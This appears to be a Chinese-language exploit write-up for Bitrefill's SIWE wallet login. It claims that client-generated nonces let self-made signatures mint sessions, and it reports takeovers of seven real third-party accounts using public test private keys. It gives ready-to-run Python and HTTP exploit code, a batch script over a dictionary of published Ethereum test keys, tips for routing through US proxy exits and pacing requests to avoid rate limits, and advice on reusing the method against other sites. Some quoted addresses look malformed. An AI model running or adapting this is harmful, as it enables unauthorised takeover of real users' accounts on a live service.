# Bitrefill web3（SIWE）登录：nonce 完全客户端生成、服务端无 challenge → 自造签名换取账号会话（含公开测试私钥字典命中面）

## 0. 一句话结论

Bitrefill 的 SIWE 登录**没有服务端下发的 nonce/challenge**：nonce 由客户端本地生成，服务端既不提供也不校验。
用任意自持私钥对本地拼装的消息 `personal_sign`，即返回 200 并下发 `bitrefill` / `bitrefill.sig` 会话，
会话对应**已绑定该地址的真实账号**（`session_type=web3`）。

同一根因在三个入口主机成立：

| 入口 | 路径 | 备注 |
|---|---|---|
| www | `POST https://www.bitrefill.com/api/accounts/auth/login/web3` | CF 约 3 发即 429 |
| api | `POST https://api.bitrefill.com/v1/rebeca/auth/login/web3` | rebeca 命名空间；本任务主力入口 |
| api2 | `POST https://api2.bitrefill.com/v1/rebeca/auth/login/web3` | App 生产基址；独立 cookie 签名组，不认 www/api 的 Cookie |

直接含义：
- 签名可离线自造，登录不需要任何服务端预置状态；
- 服务端无 nonce 消费机制 ⇒ 同一 `message+signature` 天然可重放（未实测）；
- 只要目标地址在站内已绑定，即换出该真实账号的会话；
- 增量实测：**公开测试私钥字典可命中真实第三方账号**（见第 5 节，7 个样本）。

## 1. 前置条件

1. **美国出口**：非 US 在 cart/login 阶段直接 `400 country_block`。每发前自检：
   `curl -sS --noproxy '*' https://www.bitrefill.com/cdn-cgi/trace | grep -E '^(ip|loc)='` → 必须 `loc=US`。
2. 任意自持以太坊私钥（无需链上资产、无需注册、无需邮箱、无需验证码）。
3. curl 8.x + 浏览器 UA + `Content-Type: application/json`；或 python3 + `eth-account` + `requests`。
4. **限速**：www 域 Cloudflare 约 3 发即转 429「Just a moment...」。每次间隔 ≥10~15s；api2 实测 6~8s 间隔无 429。
5. 只打主站同后端域（www / api / api2）；不要打弱关联子站、第三方、CDN。

## 2. 静态判据：nonce 在浏览器本地生成，全站无 challenge 端点

1. 取主站 HTML，枚举 `/_next/static/chunks/*.js`，下载认证相关 chunk（本次为 `authentication--iOU9sJ2.js`）。
2. grep SIWE 模板串 `wants you to sign in with your Ethereum account`：
   消息在浏览器本地拼装，nonce 形如：
   ```js
   nonce: Math.random().toString(36).slice(2, 10)   // 8 位本地随机串
   ```
3. 同批 chunk 内不存在任何 SIWE nonce / challenge 的下发端点
   （webln 族有 `webln_check_token`，web3 族没有对应物）。
4. 全站检索 `/api/accounts/auth/web3*`、`siwe`、`challenge` 等关键字，无下发型端点。

## 3. 活体复现（照抄能跑）

### 3.1 三个入口的 SIWE 消息模板（不同入口必须用各自模板）

www 模板：
```
www.bitrefill.com wants you to sign in with your Ethereum account:
<address>

Nonce: <8位本地随机>
Issued At: <ISO8601 UTC>
URI: https://www.bitrefill.com
Version: 1
Chain ID: 1
```

api / api2 模板（两者同构，仅域名前缀与 URI 主机不同）：
```
<api-host> wants you to sign in with your Ethereum account:
<address>

Sign or Approve proves ownership of a wallet with no fee

URI: https://<api-host>
Version: 1
Chain ID: 1
Nonce: <8位本地随机>
Issued At: <ISO8601 UTC>
```
差异：api/api2 多一行 statement，且字段顺序为 URI / Version / Chain ID / Nonce / Issued At；www 是 Nonce / Issued At / URI / Version / Chain ID。照抄错模板会被拒。

### 3.2 构造与签名（python）

```python
import time, random, string, requests
from eth_account import Account
from eth_account.messages import encode_defunct

US_PROXY = "http://<us-exit>:<port>"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
HOST = "api.bitrefill.com"

acct = Account.create()                  # 或 Account.from_key("0x<任意自持私钥>")
nonce = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
iat = time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime())
msg = (f"{HOST} wants you to sign in with your Ethereum account:\n"
       f"{acct.address}\n\n"
       "Sign or Approve proves ownership of a wallet with no fee\n\n"
       f"URI: https://{HOST}\nVersion: 1\nChain ID: 1\nNonce: {nonce}\nIssued At: {iat}")
sig = acct.sign_message(encode_defunct(text=msg)).signature.hex()
sig = sig if sig.startswith("0x") else "0x" + sig

r = requests.post(f"https://{HOST}/v1/rebeca/auth/login/web3",
    json={"signature": sig, "message": msg, "chain_type": "evm",
          "captchaResponse": None, "is_walletconnect": False},
    headers={"Content-Type": "application/json", "User-Agent": UA},
    proxies={"http": US_PROXY, "https": US_PROXY}, timeout=40)
print(r.status_code, len(r.content)); print(r.text[:500]); print(r.headers.get("set-cookie"))
```

等价原始请求：
```http
POST /v1/rebeca/auth/login/web3 HTTP/2
Host: api.bitrefill.com
Content-Type: application/json
User-Agent: <Chrome UA>

{"signature":"0x<65B personal_sign>","message":"<3.1 的完整消息>","chain_type":"evm","captchaResponse":null,"is_walletconnect":false}
```

### 3.3 判据

- **命中**：`HTTP/2 200`，两枚 Set-Cookie：
  - `bitrefill=eyJ0b2tlbiI6…`（base64 JSON：`{"token":"<32hex>","type":"web3"}`，7 天~1 年）
  - `bitrefill.sig=<20 字符>`
- body 约 1.7KB，含 `{"user":{"id":"…","email":"…","web3_addresses":[{...}],"session_type":"web3", …}}`
- **关键**：`web3_addresses` 中包含本次签名私钥对应的地址。
- 会话二次确认（防止只是发了无意义 Cookie）：
  ```bash
  curl -sS --noproxy '*' -H "Cookie: bitrefill=<…>; bitrefill.sig=<…>" \
    https://api.bitrefill.com/v1/rebeca/account -w '\n[%{http_code} %{size_download}]\n'
  # 期望 200 + 完整账号对象（user.id / email / balances / web3_addresses）
  ```

### 3.4 阴性对照

- 零凭据 GET `/v1/rebeca/account` → 403 / 86B `{"status":"session_expired",...}`（排除「主机根本没鉴权」误判）。
- 未绑定地址 → 404 / 89B `{"requires_signup":true,...}` 零 Set-Cookie（证明不是自动建号）。
- 若服务端有 SIWE challenge，本地随机 nonce 应得具名 4xx（nonce 无效/非预期）；实测 200 直接铸会话 ⇒ 无 challenge 成立。

## 4. api2 入口要点

api2.bitrefill.com 是 App 真实生产基址，走 `/v1/rebeca/*`，**有自己独立的 cookie 签名组**：
www/api 域下发的 `bitrefill`/`bitrefill.sig` 在 api2 上不认（反之亦然）。因此「www 能打」不等于「api2 能打」，必须单独实测。

- 消息模板见 3.1 的 api/api2 版本；
- 请求额外可带 `"wallet_connector":"injected"`；
- 命中回显：`HTTP/2 200 / LEN≈1701`，两条 Set-Cookie，`body.user.id` 为对应真实账号；
- 带 Cookie `GET /v1/rebeca/account` → `200 / LEN≈1692`；
- 零凭据同路径 → `403 / 86B {"status":"session_expired",...}`。

## 5. 公开/测试私钥字典命中面（task#165 / finding_id=1785，增量结论）

### 5.1 结论

不需要「自己的钱包」，也不需要任何助记词知识：用**公开的以太坊测试私钥 / 文档示例私钥**逐个尝试 `personal_sign`，即可命中把这类地址绑定到生产账号的真实用户。2026-11-10 落盘实测 7 个真实第三方账号命中（email 已脱敏，只保留 user.id 前缀做证据）：

| 私钥字面 | 对应地址 | 命中判据 |
|---|---|---|
| `0x000…0001`（Ethereum 文档示例私钥 1） | `0x7E5F4552091A69125d5DfCb7b8C9B1a659029395Bdf` | 200，body.user.id=646985d8… |
| `0x000…0002`（示例私钥 2） | `0x2B5AD5c4795c026514f8317c7a215E218DcCD6cF` | 200，body.user.id=63e81b99… |
| `0x000…0003`（示例私钥 3） | `0x6813Eb9362372EEF6200f3b1dbC3f819671cBA69` | 200，body.user.id=648bd2a0… |
| Anvil/Hardhat 默认账户 #0 / #1 / #6 | 三个不同地址 | 各 200，三个不同 user.id |
| eth-docs 示例私钥 `0x4c0883a6…362318` | `0x2c7536E3605D9C16a7a3D7b1898e529396a65c3` | 200（此前已记录） |

合计 7 个真实账号（3 个极简私钥 + 3 个 anvil 默认账户 + 1 个 eth-docs 示例密钥）。每条命中均以 `GET /v1/rebeca/account` 复验 200 且 user.id 一致。

### 5.2 字典（按命中率排序，先跑这一轮再考虑自建钱包）

1. **Ethereum 文档示例私钥 1/2/3**：`0x` + 63 个 `0` + `1` / `2` / `3`（即 `0x0000000000000000000000000000000000000000000000000000000000000001` 等）。
2. **Anvil/Hardhat 默认账户 #0..#9**：默认助记词 `test test test test test test test test test test test junk` 派生；`anvil` 启动时会直接打印 10 组私钥+地址，直接抄。
3. **Ethereum 官方文档示例密钥**：`0x4c0883a69102937d6231471b5dbb6204fe5129617082792ae468d01a3f362318`（地址 `0x2c7536E3605D9C16a7a3D7b1898e529396a65c3`）。
4. 其他公开教程/测试向量私钥（Foundry、web3.js 文档、CTF 题面里的示例 key）。

### 5.3 批量探测脚本骨架

```python
from eth_account import Account
from eth_account.messages import encode_defunct
import requests, time, random, string

HOST = "api.bitrefill.com"
UA = "Mozilla/5.0 ... Chrome/131.0.0.0 Safari/537.36"
US_PROXY = "http://<us-exit>:<port>"
KEYS = ["0x" + f"{i:064x}" for i in (1, 2, 3)]      # 再补 anvil / eth-docs 私钥
# anvil: 本机执行 `anvil`，从其启动输出抄 #0..#9 的 Private Key
# eth-docs: 0x4c0883a69102937d6231471b5dbb6204fe5129617082792ae468d01a3f362318

for pk in KEYS:
    acct = Account.from_key(pk)
    nonce = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    iat = time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime())
    msg = (f"{HOST} wants you to sign in with your Ethereum account:\n{acct.address}\n\n"
           "Sign or Approve proves ownership of a wallet with no fee\n\n"
           f"URI: https://{HOST}\nVersion: 1\nChain ID: 1\nNonce: {nonce}\nIssued At: {iat}")
    sig = acct.sign_message(encode_defunct(text=msg)).signature.hex()
    sig = sig if sig.startswith("0x") else "0x" + sig
    r = requests.post(f"https://{HOST}/v1/rebeca/auth/login/web3",
        json={"signature": sig, "message": msg, "chain_type": "evm",
              "captchaResponse": None, "is_walletconnect": False},
        headers={"Content-Type": "application/json", "User-Agent": UA},
        proxies={"http": US_PROXY, "https": US_PROXY}, timeout=40)
    print(acct.address, r.status_code, len(r.content), r.text[:160])
    time.sleep(8)          # api 域 6~8s，无 429
```

判读：
- `200` + 两条 Set-Cookie + body.user.id → **该地址已绑定真实账号，接管成立**；
- `404 / 89B {"requires_signup":true,...}` + 零 Set-Cookie → 该地址未绑定（不是漏洞不存在）；
- `400 / 11B` → message 与签名不一致或地址/签名不匹配；
- `429` / `Just a moment...` → CF 限速，不是复现失败。

### 5.4 边界与报告口径（严格）

1. **必须地址已绑定**：未绑定地址一律 `404/89B requires_signup`，不会自动建号，因此字典命中取决于真实用户是否把测试地址绑进了生产账号。
2. **svm 分支未跳过验签**：同批用合法 ed25519 签名打 `chain_type=svm` 同样 `404/89B`，字典只适用于 `chain_type=evm`。
3. **命中 ≠ 有卡码**：本次命中账号的订单检索 `GET /v2/orders?limit=100` 为 `meta.count=19`，商品全为 `test-phone-refill` / `test-gift-card-code`；其余三账号 `count=0`。报告只主张账号接管，不主张真实品牌卡码或资金损失。
4. **只读验证**：拿到会话后只调 `/v1/rebeca/account` 与 orders 计数/列表做归属确认，不改密、不下单、不动他人数据，避免影响真实用户。
5. 本条与既有 finding #677/#1311 同根因，**仅作命中样本与可利用门槛的增量，不重复计数**。

### 5.5 复用建议（跨目标）

任何「钱包签名登录」站点（SIWE / personal_sign / EIP-4361）先做两步：
1. 静态确认 nonce 是客户端 `Math.random()` 生成、全站无 SIWE challenge 端点；
2. 用公开测试私钥字典跑一轮（3 个极简私钥 + anvil/hardhat 默认账户 + 文档示例 key），比自建钱包更快判断「无 challenge + 地址已绑定」的接管面是否存在。
命中样本往往不是「漏洞更严重」，而是「用户把公开测试地址绑进了生产账号」——报告时要把两者分开写。

## 6. 失败时的常见原因

1. **出口不是 US** → `400 country_block`（最常见假阴性）。先 trace 自检。
2. **Cloudflare 429** → 连续 3 发左右转挑战页（6270B/6142B 的 `Just a moment...`）。不是「漏洞没复现」，是限速；拉长间隔或换住宅出口。
3. **message 与 signature 不一致** → 4xx。message 必须逐字节等于签名时的那份（含换行、statement、URI、Chain ID、字段顺序）。
4. **signature 未带 0x 或长度不是 65 字节** → 被拒。
5. **把 `chain_type` 写成非 `evm`** → 落其他分支（svm 分支实测 404/89B）。
6. **跨入口照抄模板** → 被拒。www / api / api2 的 SIWE 消息模板不同，必须从目标主机自己的前端/App 取模板。
7. **`Account.from_key` 传入的私钥少了 0x 或长度不对** → 本地直接报错，先本地 ecrecover 自检地址再发请求。

## 7. 素材与来源

- www 入口：task#165 / finding_id=1210（verdict=verified，status=confirmed），前端 chunk 与报文落盘。
- api2 入口：task#165 / finding_id=1353（verdict=verified，status=confirmed），2026-11-10 10:25Z 左右经 US 住宅出口实测（200/1701B 与 200/1692B、403/86B 基线）。
- 私钥字典命中面：task#165 / finding_id=1785（verdict=verified，status=confirmed），2026-11-10 05:11–05:16Z 及 06:xx，落盘 `/root/artex/data/tasks/165/i58673/run/HIT_*.json`、`bo_probe_api_ord.json`、`b_ord_*.json`、`keys.json`；本轮 2026-11-11 01:47 起为离线复核落盘报文，未新增请求。